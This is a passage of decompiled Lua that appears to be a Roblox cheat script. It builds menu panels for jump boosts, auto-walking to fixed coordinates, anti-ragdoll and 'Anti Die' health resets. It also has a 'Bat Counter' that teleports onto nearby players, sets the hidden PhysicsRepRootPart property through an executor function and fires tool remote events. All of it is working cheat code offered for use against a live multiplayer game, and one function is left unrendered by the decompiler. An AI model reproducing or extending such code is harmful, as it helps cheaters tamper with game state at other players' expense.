    v85.BackgroundColor3 = v5
    v85.Text = "R"
    v85.Font = Enum.Font.GothamBold
    v85.TextSize = 12
    v85.TextColor3 = v12
    v85.AutoButtonColor = false
    v85.Parent = v72
    local v86 = Instance.new("UICorner", v85)
    v86.CornerRadius = UDim.new(0, 6)
    local v87 = Instance.new("UIStroke", v85)
    v87.Color = v8
    v87.Thickness = 1.5
    v85.MouseButton1Click:Connect(function() -- [fn_2_54]
        v78.Text = "16"
        v82.Text = "16"
    end)
    local v88 = function(b1) -- [fn_2_55]
        b1:GetPropertyChangedSignal("Text"):Connect(function() -- [fn_2_55_1]
            local x1 = b1.Text:gsub("%D", "")
            if b1.Text ~= x1 then
                b1.Text = x1
            end
        end)
    end
    v88(v78)
    v88(v82)
    local v72 = Instance.new("Frame")
    v72.Name = "JumpPanel"
    v72.Size = UDim2.new(1, 0, 0, 92)
    v72.BackgroundColor3 = v6
    v72.BorderSizePixel = 0
    v72.LayoutOrder = 3
    v72.Parent = v45
    local v73 = Instance.new("UICorner", v72)
    v73.CornerRadius = UDim.new(0, 10)
    local v74 = Instance.new("UIStroke", v72)
    v74.Color = v8
    v74.Thickness = 1.5
    local v75 = Instance.new("TextLabel")
    v75.BackgroundTransparency = 1
    v75.Position = UDim2.new(0, 8, 0, 4)
    v75.Size = UDim2.new(0, 100, 0, 16)
    v75.Text = "JUMP"
    v75.Font = Enum.Font.GothamBold
    v75.TextSize = 11
    v75.TextColor3 = v12
    v75.TextXAlignment = Enum.TextXAlignment.Left
    v75.Parent = v72
    local v76 = Instance.new("TextButton")
    v76.Size = UDim2.new(0, 16, 0, 16)
    v76.Position = UDim2.new(1, -22, 0, 4)
    v76.BackgroundTransparency = 1
    v76.Text = "X"
    v76.Font = Enum.Font.GothamBold
    v76.TextSize = 12
    v76.TextColor3 = v11
    v76.AutoButtonColor = false
    v76.Parent = v72
    v76.MouseButton1Click:Connect(function() -- [fn_2_56]
        v72.Visible = false
    end)
    local v77 = game:GetService("RunService")
    local v78 = 55
    local v79 = false
    local v80 = false
    local v81 = function() -- [fn_2_57]
        local w1 = v3.Character
        if not w1 then
            return nil
        end
        local t2 = w1:FindFirstChildOfClass("Humanoid")
        local t3 = w1:FindFirstChild("HumanoidRootPart")
        --[[ VM op 111 could not be rendered (loop with operand-dependent bounds that are not constant); operands 2 1 3 0 0 ]]
    end
    local v82, v83 = 55, 0.08
    local v84 = 0
    local v85 = nil
    local v86 = function() -- [fn_2_58]
        if v85 then
            return
        end
        v85 = v77.Heartbeat:Connect(function() -- [fn_2_58_1]
            if not v79 then
                return
            end
            pcall(function() -- [fn_2_58_1_1]
                local y1, y2 = v81()
                if (not y1) or (not y2) then
                    return
                end
                local y3 = tick()
                local y4 = (v2:IsKeyDown(Enum.KeyCode.Space) or v2:IsKeyDown(Enum.KeyCode.ButtonA)) or (y1.Jump == true)
                if y4 and ((y3 - v84) >= v83) then
                    v84 = y3
                    y2.Velocity = Vector3.new(y2.Velocity.X, v82, y2.Velocity.Z)
                end
            end)
        end)
    end
    local v87 = function() -- [fn_2_59]
        if v85 then
            v85:Disconnect()
            v85 = nil
        end
    end
    v2.InputBegan:Connect(function(b1, b2) -- [fn_2_60]
        if b2 or (not v79) then
            return
        end
        if (b1.KeyCode == Enum.KeyCode.Space) or (b1.KeyCode == Enum.KeyCode.ButtonA) then
            v84 = tick() - v83
        end
    end)
    v52(v72, UDim2.new(0, 8, 0, 26), "Hold Jump", UDim2.new(0, 100, 0, 18))
    v51(v72, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_61]
        v79 = b1
        if b1 then
            v86()
        else
            v87()
        end
    end)
    v52(v72, UDim2.new(0, 8, 0, 58), "Manual Jump", UDim2.new(0, 100, 0, 18))
    v51(v72, UDim2.new(1, -44, 0, 58), false, function(b1) -- [fn_2_62]
        v80 = b1
    end)
    v2.JumpRequest:Connect(function() -- [fn_2_63]
        if not v80 then
            return
        end
        local w1, w2 = v81()
        if w2 then
            local w3 = w2.AssemblyLinearVelocity
            w2.AssemblyLinearVelocity = Vector3.new(w3.X, v78, w3.Z)
        end
    end)
    local v72 = game:GetService("RunService")
    local v73 = {L1 = Vector3.new(-476.48, -6.28, 92.73), L2 = Vector3.new(-483.12, -4.95, 94.8), L_FACE = Vector3.new(-482.25, -4.96, 92.09), R1 = Vector3.new(-476.16, -6.52, 25.62), R2 = Vector3.new(-483.06, -5.03, 25.48), R_FACE = Vector3.new(-482.06, -6.93, 35.47)}
    local v74 = Instance.new("Frame")
    v74.Name = "AutoPanel"
    v74.Size = UDim2.new(1, 0, 0, 92)
    v74.BackgroundColor3 = v6
    v74.BorderSizePixel = 0
    v74.LayoutOrder = 4
    v74.Parent = v45
    local v75 = Instance.new("UICorner", v74)
    v75.CornerRadius = UDim.new(0, 10)
    local v76 = Instance.new("UIStroke", v74)
    v76.Color = v8
    v76.Thickness = 1.5
    local v77 = Instance.new("TextLabel")
    v77.BackgroundTransparency = 1
    v77.Position = UDim2.new(0, 8, 0, 4)
    v77.Size = UDim2.new(0, 100, 0, 16)
    v77.Text = "AUTO"
    v77.Font = Enum.Font.GothamBold
    v77.TextSize = 11
    v77.TextColor3 = v12
    v77.TextXAlignment = Enum.TextXAlignment.Left
    v77.Parent = v74
    local v78 = Instance.new("TextButton")
    v78.Size = UDim2.new(0, 16, 0, 16)
    v78.Position = UDim2.new(1, -22, 0, 4)
    v78.BackgroundTransparency = 1
    v78.Text = "X"
    v78.Font = Enum.Font.GothamBold
    v78.TextSize = 12
    v78.TextColor3 = v11
    v78.AutoButtonColor = false
    v78.Parent = v74
    v78.MouseButton1Click:Connect(function() -- [fn_2_64]
        v74.Visible = false
    end)
    local v79 = {left = nil, right = nil}
    local v80 = {}
    local v81 = function() -- [fn_2_65]
        local w1 = v22:FindFirstChild("NormalSpeed", true)
        return (w1 and tonumber(w1.Text)) or 60
    end
    local v82 = function(b1) -- [fn_2_66]
        if v79[b1] then
            v79[b1]:Disconnect()
            v79[b1] = nil
        end
        local w2 = v3.Character
        local w3 = w2 and w2:FindFirstChildOfClass("Humanoid")
        if w3 then
            w3:Move(Vector3.zero, false)
        end
        if v80[b1] then
            v80[b1](false)
        end
    end
    local v83 = function(b1) -- [fn_2_67]
        local w2 = ((b1 == "left") and "right") or "left"
        if v79[w2] then
            v82(w2)
        end
        if v79[b1] then
            v79[b1]:Disconnect()
        end
        local w3 = ((b1 == "left") and v73.L1) or v73.R1
        local w4 = ((b1 == "left") and v73.L2) or v73.R2
        local w5 = ((b1 == "left") and v73.L_FACE) or v73.R_FACE
        local w6 = 1
        v79[b1] = v72.Heartbeat:Connect(function() -- [fn_2_67_1]
            local x1 = v3.Character
            if not x1 then
                return
            end
            local x2 = x1:FindFirstChild("HumanoidRootPart")
            local x3 = x1:FindFirstChildOfClass("Humanoid")
            if (not x2) or (not x3) then
                return
            end
            local x4 = v81()
            local x5 = ((w6 == 1) and w3) or w4
            local x6 = Vector3.new(x5.X, x2.Position.Y, x5.Z)
            if (x6 - x2.Position).Magnitude < 1 then
                if w6 == 1 then
                    w6 = 2
                    x5 = w4
                else
                    x3:Move(Vector3.zero, false)
                    x2.AssemblyLinearVelocity = Vector3.zero
                    v82(b1)
                    local x7 = Vector3.new(w5.X, x2.Position.Y, w5.Z)
                    if (x7 - x2.Position).Magnitude > 0.01 then
                        x2.CFrame = CFrame.new(x2.Position, x7)
                    end
                    return
                end
            end
            local x7 = x5 - x2.Position
            local x8 = Vector3.new(x7.X, 0, x7.Z)
            if x8.Magnitude < 0.001 then
                return
            end
            local x9 = x8.Unit
            x3:Move(x9, false)
            x2.AssemblyLinearVelocity = Vector3.new(x9.X * x4, x2.AssemblyLinearVelocity.Y, x9.Z * x4)
        end)
    end
    v52(v74, UDim2.new(0, 8, 0, 26), "Auto Left", UDim2.new(0, 100, 0, 18))
    local v84, v85 = v51(v74, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_68]
        if b1 then
            v83("left")
        else
            v82("left")
        end
    end)
    v52(v74, UDim2.new(0, 8, 0, 58), "Auto Right", UDim2.new(0, 100, 0, 18))
    local v86, v87 = v51(v74, UDim2.new(1, -44, 0, 58), false, function(b1) -- [fn_2_69]
        if b1 then
            v83("right")
        else
            v82("right")
        end
    end)
    v80.left = v85
    v80.right = v87
    v46.AutoLeft = {get = function() -- [fn_2_70]
        return v79.left ~= nil
    end, set = function(b1) -- [fn_2_71]
        v85(b1)
        if b1 then
            v83("left")
        else
            v82("left")
        end
    end}
    v46.AutoRight = {get = function() -- [fn_2_72]
        return v79.right ~= nil
    end, set = function(b1) -- [fn_2_73]
        v87(b1)
        if b1 then
            v83("right")
        else
            v82("right")
        end
    end}
    v45 = v44.COMBAT
    local v72 = game:GetService("RunService")
    local v73 = v3
    local v74 = {Enabled = false, Mode = "V1", Connection = nil, CharConn = nil, NoSplatterCooldown = 0}
    local v75 = function() -- [fn_2_74]
        return v73.Character
    end
    local v76 = function(b1) -- [fn_2_75]
        if not b1 then
            return false
        end
        local w2 = b1:GetState()
        return ((b1.PlatformStand or (w2 == Enum.HumanoidStateType.Physics)) or (w2 == Enum.HumanoidStateType.Ragdoll)) or (w2 == Enum.HumanoidStateType.FallingDown)
    end
    local v77 = function() -- [fn_2_76]
        local w1 = v75()
        if not w1 then
            return
        end
        local w2 = w1:FindFirstChildOfClass("Humanoid")
        local w3 = w1:FindFirstChild("HumanoidRootPart")
        if ((not w2) or (not w3)) or (w2.Health <= 0) then
            return
        end
        pcall(function() -- [fn_2_76_1]
            w2:ChangeState(Enum.HumanoidStateType.GettingUp)
            w3.Velocity = Vector3.zero
            w3.RotVelocity = Vector3.zero
            w3.AssemblyLinearVelocity = Vector3.zero
            w3.AssemblyAngularVelocity = Vector3.zero
            for x4, x5 in ipairs(w1:GetDescendants()) do
                if x5:IsA("Motor6D") then
                    x5.Enabled = true
                end
                if not (x5:IsA("Constraint")) then
                    continue
                end
                x5.Enabled = true
            end
            if workspace.CurrentCamera then
                workspace.CurrentCamera.CameraSubject = w2
            end
            local x1 = v73:FindFirstChild("PlayerScripts") and v73.PlayerScripts:FindFirstChild("PlayerModule")
            if x1 then
                local x2 = x1:FindFirstChild("ControlModule")
                if x2 then
                    local x3, x4 = pcall(require, x2)
                    if (x3 and x4) and x4.Enable then
                        pcall(function() -- [fn_2_76_1_1]
                            x4:Enable()
                        end)
                    end
                end
            end
            w2.AutoRotate = true
            w2.PlatformStand = false
            w2.Sit = false
        end)
    end
    local v78 = function(b1, b2, b3) -- [fn_2_77]
        if ((not b1) or (not b2)) or (not b3) then
            return
        end
        pcall(function() -- [fn_2_77_1]
            v73:SetAttribute("RagdollEndTime", workspace:GetServerTimeNow())
        end)
        for w7, w8 in ipairs(b1:GetDescendants()) do
            if w8:IsA("BallSocketConstraint") then
                w8:Destroy()
                continue
            end
            if not (w8:IsA("Attachment") and w8.Name:find("RagdollAttachment")) then
                continue
            end
            w8:Destroy()
        end
        for w7, w8 in ipairs(b1:GetDescendants()) do
            if not (w8:IsA("Motor6D") and (not w8.Enabled)) then
                continue
            end
            w8.Enabled = true
        end
        if b2.Health > 0 then
            pcall(function() -- [fn_2_77_2]
                b2:ChangeState(Enum.HumanoidStateType.Running)
            end)
        end
        if workspace.CurrentCamera then
            workspace.CurrentCamera.CameraSubject = b2
        end
        b3.Anchored = false
        b3.AssemblyLinearVelocity = Vector3.zero
        b3.AssemblyAngularVelocity = Vector3.zero
    end
    local v79 = function() -- [fn_2_78]
        if not v74.Enabled then
            return
        end
        local w1 = v75()
        if not w1 then
            return
        end
        local w2 = w1:FindFirstChildOfClass("Humanoid")
        if (not w2) or (w2.Health <= 0) then
            return
        end
        local w3 = w1:FindFirstChild("HumanoidRootPart")
        local w4 = v76(w2)
        if v74.Mode == "V2" then
            if w4 then
                local w5 = tick()
                if (w5 - (v74.NoSplatterCooldown or 0)) > 0.15 then
                    v74.NoSplatterCooldown = w5
                    v77()
                end
            end
            return
        end
        if not w3 then
            return
        end
        local w5 = v73:GetAttribute("RagdollEndTime")
        if w5 and ((w5 - workspace:GetServerTimeNow()) > 0) then
            w4 = true
        end
        if w4 then
            v78(w1, w2, w3)
        end
    end
    local v80 = function() -- [fn_2_79]
        if not v74.Enabled then
            return
        end
        if v74.Connection then
            v74.Connection:Disconnect()
            v74.Connection = nil
        end
        v74.Connection = v72.Heartbeat:Connect(v79)
    end
    local v81 = function(b1) -- [fn_2_80]
        if v74.Connection then
            v74.Connection:Disconnect()
            v74.Connection = nil
        end
        if v74.CharConn then
            pcall(function() -- [fn_2_80_1]
                v74.CharConn:Disconnect()
            end)
            v74.CharConn = nil
        end
        v74.Mode = ((b1 == "V2") and "V2") or "V1"
        v74.Enabled = true
        v74.NoSplatterCooldown = 0
        v74.Connection = v72.Heartbeat:Connect(v79)
        v74.CharConn = v73.CharacterAdded:Connect(function() -- [fn_2_80_2]
            task.wait(0.5)
            if v74.Enabled then
                v80()
            end
        end)
    end
    local v82 = function() -- [fn_2_81]
        v74.Enabled = false
        if v74.Connection then
            v74.Connection:Disconnect()
            v74.Connection = nil
        end
        if v74.CharConn then
            v74.CharConn:Disconnect()
            v74.CharConn = nil
        end
    end
    local v83 = function(b1) -- [fn_2_82]
        v82()
        if b1 == "v1" then
            v81("V1")
        elseif b1 == "v2" then
            v81("V2")
        end
    end
    local v84 = {enabled = false, loop = nil, healthConn = nil, charConn = nil, invincibleUntil = 0}
    local v85, v86 = 50, 0.75
    v87 = function(b1) -- [fn_2_83]
        if (not b1) or (not b1.Parent) then
            return
        end
        local w2 = b1.MaxHealth or 100
        if (w2 <= 0) or (w2 == math.huge) then
            w2 = 100
        end
        pcall(function() -- [fn_2_83_1]
            b1.Health = w2
            if b1.MaxHealth < w2 then
                b1.MaxHealth = w2
            end
        end)
        v84.invincibleUntil = tick() + v86
        pcall(function() -- [fn_2_83_2]
            for x4, x5 in ipairs(b1.Parent:GetChildren()) do
                if x5:IsA("NumberValue") then
                    local x6 = x5.Name:lower()
                    if (x6:find("health") or x6:find("hp")) or x6:find("life") then
                        x5.Value = w2
                    end
                end
                if not (x5:IsA("BoolValue") and x5.Name:lower():find("dead")) then
                    continue
                end
                x5.Value = false
            end
        end)
    end
    local v88 = function(b1, b2, b3) -- [fn_2_84]
        v87(b1)
        pcall(function() -- [fn_2_84_1]
            b1:ChangeState(Enum.HumanoidStateType.GettingUp)
            b1:ChangeState(Enum.HumanoidStateType.Running)
        end)
        if b2 then
            pcall(function() -- [fn_2_84_2]
                b2.CFrame = CFrame.new(b2.Position + Vector3.new(0, b3, 0))
                b2.AssemblyLinearVelocity = Vector3.zero
            end)
        end
    end
    local v89 = function(b1, b2) -- [fn_2_85]
        if b2.Health < (b2.MaxHealth or 100) then
            v87(b2)
        end
        if (tick() < v84.invincibleUntil) and (b2.Health < (b2.MaxHealth or 100)) then
            b2.Health = b2.MaxHealth or 100
        end
        local w3 = b2:GetState()
        if (((w3 == Enum.HumanoidStateType.Physics) or (w3 == Enum.HumanoidStateType.Ragdoll)) or (w3 == Enum.HumanoidStateType.FallingDown)) or (w3 == Enum.HumanoidStateType.Dead) then
            pcall(function() -- [fn_2_85_1]
                b2:ChangeState(Enum.HumanoidStateType.GettingUp)
                b2:ChangeState(Enum.HumanoidStateType.Running)
            end)
            v87(b2)
            if b1 then
                pcall(function() -- [fn_2_85_2]
                    b1.AssemblyAngularVelocity = Vector3.zero
                end)
            end
        end
        if b2.Health <= 0 then
            v88(b2, b1, 2)
        end
    end
    local v90 = function(b1) -- [fn_2_86]
        if v84.healthConn then
            v84.healthConn:Disconnect()
            v84.healthConn = nil
        end
        local w2 = b1 and (b1:FindFirstChildOfClass("Humanoid") or b1:WaitForChild("Humanoid", 3))
        if not w2 then
            return
        end
        v84.healthConn = w2:GetPropertyChangedSignal("Health"):Connect(function() -- [fn_2_86_1]
            if not v84.enabled then
                return
            end
            if w2.Health < (w2.MaxHealth or 100) then
                v87(w2)
            end
            if w2.Health <= 0 then
                v88(w2, b1:FindFirstChild("HumanoidRootPart"), 3)
            end
        end)
        if w2.Health < (w2.MaxHealth or 100) then
            v87(w2)
        end
    end
    local v91 = function() -- [fn_2_87]
        if v84.enabled then
            return
        end
        v84.enabled = true
        v84.loop = v72.Heartbeat:Connect(function() -- [fn_2_87_1]
            local x1 = v73.Character
            if not x1 then
                return
            end
            local x2 = x1:FindFirstChildOfClass("Humanoid")
            local x3 = x1:FindFirstChild("HumanoidRootPart")
            if not x2 then
                return
            end
            if x2.Health <= 0 then
                v88(x2, x3, 3)
            elseif (x2.Health <= v85) or (x2.Health < (x2.MaxHealth or 100)) then
                v87(x2)
            end
            v89(x3, x2)
        end)
        if v73.Character then
            v90(v73.Character)
        end
        v84.charConn = v73.CharacterAdded:Connect(function(c1) -- [fn_2_87_2]
            if not v84.enabled then
                return
            end
            task.wait(0.05)
            v90(c1)
            local x2 = c1:FindFirstChildOfClass("Humanoid")
            if x2 then
                v87(x2)
            end
        end)
    end
    local v92 = function() -- [fn_2_88]
        v84.enabled = false
        if v84.loop then
            v84.loop:Disconnect()
            v84.loop = nil
        end
        if v84.healthConn then
            v84.healthConn:Disconnect()
            v84.healthConn = nil
        end
        if v84.charConn then
            v84.charConn:Disconnect()
            v84.charConn = nil
        end
        pcall(function() -- [fn_2_88_1]
            local x1 = v73.Character
            local x2 = x1 and x1:FindFirstChildOfClass("Humanoid")
            if not x2 then
                return
            end
            x2:SetStateEnabled(Enum.HumanoidStateType.Dead, true)
            x2:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, true)
            x2:SetStateEnabled(Enum.HumanoidStateType.FallingDown, true)
            x2.BreakJointsOnDeath = true
        end)
    end
    local v93 = nil
    local v94 = function() -- [fn_2_89]
        local w1 = v73.Character
        if not w1 then
            return
        end
        local w2 = w1:FindFirstChildOfClass("Humanoid")
        if w2 then
            for w6, w7 in ipairs(w2:GetPlayingAnimationTracks()) do
                pcall(function() -- [fn_2_89_1]
                    w7:Stop()
                end)
            end
        end
        local w3 = w1:FindFirstChild("Animate")
        if w3 then
            v93 = w3:Clone()
            w3:Destroy()
        end
    end
    local v95 = function() -- [fn_2_90]
        local w1 = v73.Character
        if w1 and (not w1:FindFirstChild("Animate")) then
            local w2 = game:GetService("StarterPlayer"):FindFirstChildOfClass("StarterCharacterScripts")
            local w3 = w2 and w2:FindFirstChild("Animate")
            if w3 then
                w3:Clone().Parent = w1
            elseif v93 then
                v93:Clone().Parent = w1
            end
        end
        v93 = nil
    end
    local v96 = Instance.new("Frame")
    v96.Name = "CombatPanel"
    v96.Size = UDim2.new(1, 0, 0, 122)
    v96.BackgroundColor3 = v6
    v96.BorderSizePixel = 0
    v96.LayoutOrder = 1
    v96.Parent = v45
    local v97 = Instance.new("UICorner", v96)
    v97.CornerRadius = UDim.new(0, 10)
    local v98 = Instance.new("UIStroke", v96)
    v98.Color = v8
    v98.Thickness = 1.5
    local v99 = Instance.new("TextLabel")
    v99.BackgroundTransparency = 1
    v99.Position = UDim2.new(0, 8, 0, 4)
    v99.Size = UDim2.new(0, 100, 0, 16)
    v99.Text = "PROTECTION"
    v99.Font = Enum.Font.GothamBold
    v99.TextSize = 11
    v99.TextColor3 = v12
    v99.TextXAlignment = Enum.TextXAlignment.Left
    v99.Parent = v96
    v52(v96, UDim2.new(0, 8, 0, 26), "Anti Ragdoll", UDim2.new(0, 70, 0, 18))
    local v100 = v53(v96, UDim2.new(1, -68, 0, 26), UDim2.new(0, 28, 0, 18), "V1", false)
    local v101 = v53(v96, UDim2.new(1, -36, 0, 26), UDim2.new(0, 28, 0, 18), "V2", false)
    local v102 = "off"
    local v103 = function(b1, b2) -- [fn_2_91]
        b1.BackgroundColor3 = (b2 and v9) or v5
        b1.TextColor3 = (b2 and v10) or v11
        local w3 = b1:FindFirstChildOfClass("UIStroke")
        if w3 then
            w3.Color = (b2 and v8) or v7
        end
    end
    local v104 = function(b1) -- [fn_2_92]
        v102 = b1
        v103(v100, b1 == "v1")
        v103(v101, b1 == "v2")
        v83(b1)
    end
    v100.MouseButton1Click:Connect(function() -- [fn_2_93]
        v104(((v102 == "v1") and "off") or "v1")
    end)
    v101.MouseButton1Click:Connect(function() -- [fn_2_94]
        v104(((v102 == "v2") and "off") or "v2")
    end)
    v47.arMode = {get = function() -- [fn_2_95]
        return v102
    end, set = function(b1) -- [fn_2_96]
        v104(b1)
    end}
    v52(v96, UDim2.new(0, 8, 0, 58), "Anti Die", UDim2.new(0, 100, 0, 18))
    v51(v96, UDim2.new(1, -44, 0, 58), false, function(b1) -- [fn_2_97]
        if b1 then
            v91()
        else
            v92()
        end
    end)
    v52(v96, UDim2.new(0, 8, 0, 90), "Unwalk", UDim2.new(0, 100, 0, 18))
    v51(v96, UDim2.new(1, -44, 0, 90), false, function(b1) -- [fn_2_98]
        if b1 then
            v94()
        else
            v95()
        end
    end)
    v45 = v44.MAIN
    v45 = v44.COMBAT
    local v72 = game:GetService("RunService")
    local v73 = v3
    local v74 = v1
    local v75 = false
    local v76 = false
    local v77 = false
    local v78 = nil
    local v79 = 0.08
    local v80 = 0
    local v81 = function(b1) -- [fn_2_99]
        if (not b1) or (not b1.Character) then
            return false
        end
        local w2 = b1.Character:FindFirstChildOfClass("Humanoid")
        if not w2 then
            return false
        end
        local w3 = w2:GetState()
        return ((w3 == Enum.HumanoidStateType.Physics) or (w3 == Enum.HumanoidStateType.Ragdoll)) or (w3 == Enum.HumanoidStateType.FallingDown)
    end
    local v82 = function(b1) -- [fn_2_100]
        if (not b1) or (not b1.Character) then
            return false
        end
        for w5, w6 in ipairs(b1.Character:GetChildren()) do
            if not (w6:IsA("Tool")) then
                continue
            end
            if (w6:FindFirstChild("Handle") or w6.Name:find("Animal")) or w6.Name:find("Pet") then
                return true
            end
        end
        return false
    end
    local v83 = function() -- [fn_2_101]
        local w1 = v73.Character
        local w2 = w1 and w1:FindFirstChild("HumanoidRootPart")
        if not w2 then
            return nil
        end
        local w3, w4 = nil, math.huge
        for w8, w9 in ipairs(v74:GetPlayers()) do
            if not (((w9 ~= v73) and w9.Character) and v82(w9)) then
                continue
            end
            local w10 = w9.Character:FindFirstChild("HumanoidRootPart")
            local w11 = w9.Character:FindFirstChildOfClass("Humanoid")
            if (w10 and w11) and (w11.Health > 0) then
                local w12 = (w10.Position - w2.Position).Magnitude
                if (w12 < 12) and (w12 < w4) then
                    w4 = w12
                    w3 = w9
                end
            end
        end
        return w3
    end
    local v84 = function() -- [fn_2_102]
        local w1 = v73.Character
        if not w1 then
            return nil
        end
        local w2 = function(c1) -- [fn_2_102_1]
            local x2 = c1.Name:lower()
            return ((x2:find("bat") or x2:find("slap")) or x2:find("sword")) or x2:find("knife")
        end
        for w6, w7 in ipairs(w1:GetChildren()) do
            if not (w7:IsA("Tool") and w2(w7)) then
                continue
            end
            return w7
        end
        local w3 = v73:FindFirstChildOfClass("Backpack")
        if w3 then
            for w7, w8 in ipairs(w3:GetChildren()) do
                if not (w8:IsA("Tool") and w2(w8)) then
                    continue
                end
                w8.Parent = w1
                return w8
            end
            for w7, w8 in ipairs(w3:GetChildren()) do
                if not (w8:IsA("Tool")) then
                    continue
                end
                w8.Parent = w1
                return w8
            end
        end
        return nil
    end
    local v85 = function() -- [fn_2_103]
        if v77 then
            return
        end
        v77 = true
        pcall(function() -- [fn_2_103_1]
            local x1 = v84()
            if x1 then
                x1:Activate()
                local x2 = x1:FindFirstChildWhichIsA("RemoteEvent")
                if x2 then
                    x2:FireServer()
                end
            end
        end)
        task.delay(v79, function() -- [fn_2_103_2]
            v77 = false
        end)
    end
    local v86 = function() -- [fn_2_104]
        local w1 = tick()
        if (w1 - v80) < 0.01 then
            return
        end
        if v76 then
            return
        end
        v76 = true
        v80 = w1
        local w2 = v83()
        if ((not w2) or v81(w2)) or (not v82(w2)) then
            v76 = false
            return
        end
        local w3 = v73.Character
        local w4 = w3 and w3:FindFirstChild("HumanoidRootPart")
        local w5 = w2.Character and w2.Character:FindFirstChild("HumanoidRootPart")
        if w4 and w5 then
            if sethiddenproperty then
                pcall(sethiddenproperty, w4, "PhysicsRepRootPart", w5)
            end
            local w6 = w5.Position + Vector3.new(0, 0.9, 0)
            if (w4.Position - w6).Magnitude > 8 then
                w4.CFrame = CFrame.new(w6)
            end
            v85()
            task.delay(0.05, v85)
            task.delay(0.1, v85)
        end
        task.delay(0.2, function() -- [fn_2_104_1]
            v76 = false
        end)
    end
    local v87 = function() -- [fn_2_105]
        if v78 then
            v78:Disconnect()
            v78 = nil
        end
        v76 = false
        v77 = false
    end
    local v88 = function() -- [fn_2_106]
        if v78 then
            return
        end
        v78 = v72.Heartbeat:Connect(function() -- [fn_2_106_1]
            if (not v75) or v76 then
                return
            end
            local x1 = v73.Character
            local x2 = x1 and x1:FindFirstChildOfClass("Humanoid")
            if (not x2) or (x2.Health <= 0) then
                return
            end
            local x3 = x2:GetState()
            local x4 = ((((x3 == Enum.HumanoidStateType.Physics) or (x3 == Enum.HumanoidStateType.Ragdoll)) or (x3 == Enum.HumanoidStateType.FallingDown)) or (x3 == Enum.HumanoidStateType.GettingUp)) or (x3 == Enum.HumanoidStateType.Stunned)
            if x4 then
                local x5 = v83()
                if (x5 and (not v81(x5))) and v82(x5) then
                    v86()
                end
            end
        end)
    end
    local v89 = 25
    local v90 = false
    local v91 = false
    local v92 = 0
    local v93 = {}
    local v94 = nil
    local v95 = function() -- [fn_2_107]
        local w1 = function(c1) -- [fn_2_107_1]
            local x2 = c1.Name:lower()
            return (x2:find("medusa") or x2:find("head")) or x2:find("stone")
        end
        local w2 = v73.Character
        if not w2 then
            return nil
        end
        for w6, w7 in ipairs(w2:GetChildren()) do
            if not (w7:IsA("Tool") and w1(w7)) then
                continue
            end
            return w7
        end
        local w3 = v73:FindFirstChild("Backpack")
        if w3 then
            for w7, w8 in ipairs(w3:GetChildren()) do
                if not (w8:IsA("Tool") and w1(w8)) then
                    continue
                end
                return w8
            end
        end
        return nil
    end
    local v96 = function() -- [fn_2_108]
        if v91 then
            return
        end
        if (tick() - v92) < v89 then
            return
        end
        local w1 = v73.Character
        if not w1 then
            return
        end
        v91 = true
        local w2 = v95()
        if not w2 then
            v91 = false
            return
        end
        if w2.Parent ~= w1 then
            local w3 = w1:FindFirstChildOfClass("Humanoid")
            if w3 then
                w3:EquipTool(w2)
            end
        end
        pcall(function() -- [fn_2_108_1]
            w2:Activate()
        end)
        v92 = tick()
        v91 = false
    end
    local v97 = function(b1) -- [fn_2_109]
        return b1:GetPropertyChangedSignal("Anchored"):Connect(function() -- [fn_2_109_1]
            if (v90 and b1.Anchored) and (b1.Transparency == 1) then
                v96()
            end
        end)
    end
    local v98 = function() -- [fn_2_110]
        for w4, w5 in pairs(v93) do
            pcall(function() -- [fn_2_110_1]
                w5:Disconnect()
            end)
        end
        v93 = {}
    end
    local v99 = function(b1) -- [fn_2_111]
        v98()
        if (not b1) or (not v90) then
            return
        end
        for w5, w6 in ipairs(b1:GetDescendants()) do
            if not (w6:IsA("BasePart")) then
                continue
            end
            table.insert(v93, v97(w6))
        end
        table.insert(v93, b1.DescendantAdded:Connect(function(c1) -- [fn_2_111_1]
            if c1:IsA("BasePart") then
                table.insert(v93, v97(c1))
            end
        end))
    end
    local v100 = function() -- [fn_2_112]
        v98()
        if v94 then
            v94:Disconnect()
            v94 = nil
        end
    end
    local v101 = Instance.new("Frame")
    v101.Name = "CounterPanel"
    v101.Size = UDim2.new(1, 0, 0, 92)
    v101.BackgroundColor3 = v6
    v101.BorderSizePixel = 0
    v101.LayoutOrder = 2
    v101.Parent = v45
    local v102 = Instance.new("UICorner", v101)
    v102.CornerRadius = UDim.new(0, 10)
    local v103 = Instance.new("UIStroke", v101)
    v103.Color = v8
    v103.Thickness = 1.5
    local v104 = Instance.new("TextLabel")
    v104.BackgroundTransparency = 1
    v104.Position = UDim2.new(0, 8, 0, 4)
    v104.Size = UDim2.new(0, 100, 0, 16)
    v104.Text = "COUNTER"
    v104.Font = Enum.Font.GothamBold
    v104.TextSize = 11
    v104.TextColor3 = v12
    v104.TextXAlignment = Enum.TextXAlignment.Left
    v104.Parent = v101
    v52(v101, UDim2.new(0, 8, 0, 26), "Bat Counter V2", UDim2.new(0, 100, 0, 18))
    v51(v101, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_113]
        v75 = b1
        if b1 then
            v88()
        else
            v87()
        end
    end)
    v52(v101, UDim2.new(0, 8, 0, 58), "Medusa Counter", UDim2.new(0, 100, 0, 18))
    v51(v101, UDim2.new(1, -44, 0, 58), false, function(b1) -- [fn_2_114]
        v90 = b1
        if b1 then
            v99(v73.Character)
            if v94 then
                v94:Disconnect()
            end
            v94 = v73.CharacterAdded:Connect(function(c1) -- [fn_2_114_1]
                v99(c1)
            end)
        else
            v100()
        end
    end)
    v45 = v44.MAIN
    v45 = v44.COMBAT
    local v72 = game:GetService("RunService")
    local v73 = v3
    local v74 = 0.2
    local v75 = 150
    local v76 = 1
    local v77 = false
    local v78 = 0
    local v79 = nil
    local v80 = nil
    local v81 = nil
    local v82 = function(b1) -- [fn_2_115]
        if v81 then
            v81(b1)
        end
    end
    local v83 = function(b1, b2) -- [fn_2_116]
        local w3 = RaycastParams.new()
        w3.FilterDescendantsInstances = {b1}
        w3.FilterType = Enum.RaycastFilterType.Exclude
        local w4 = workspace:Raycast(b2.Position, Vector3.new(0, -2000, 0), w3)
        if w4 then
            local w5 = b1:FindFirstChildOfClass("Humanoid")
            local w6 = ((w5 and w5.HipHeight) or 2) + (b2.Size.Y / 2)
            b2.CFrame = CFrame.new(b2.Position.X, w4.Position.Y + w6, b2.Position.Z)
        end
    end
    local v84 = function() -- [fn_2_117]
        v77 = false
        if v79 then
            v79:Disconnect()
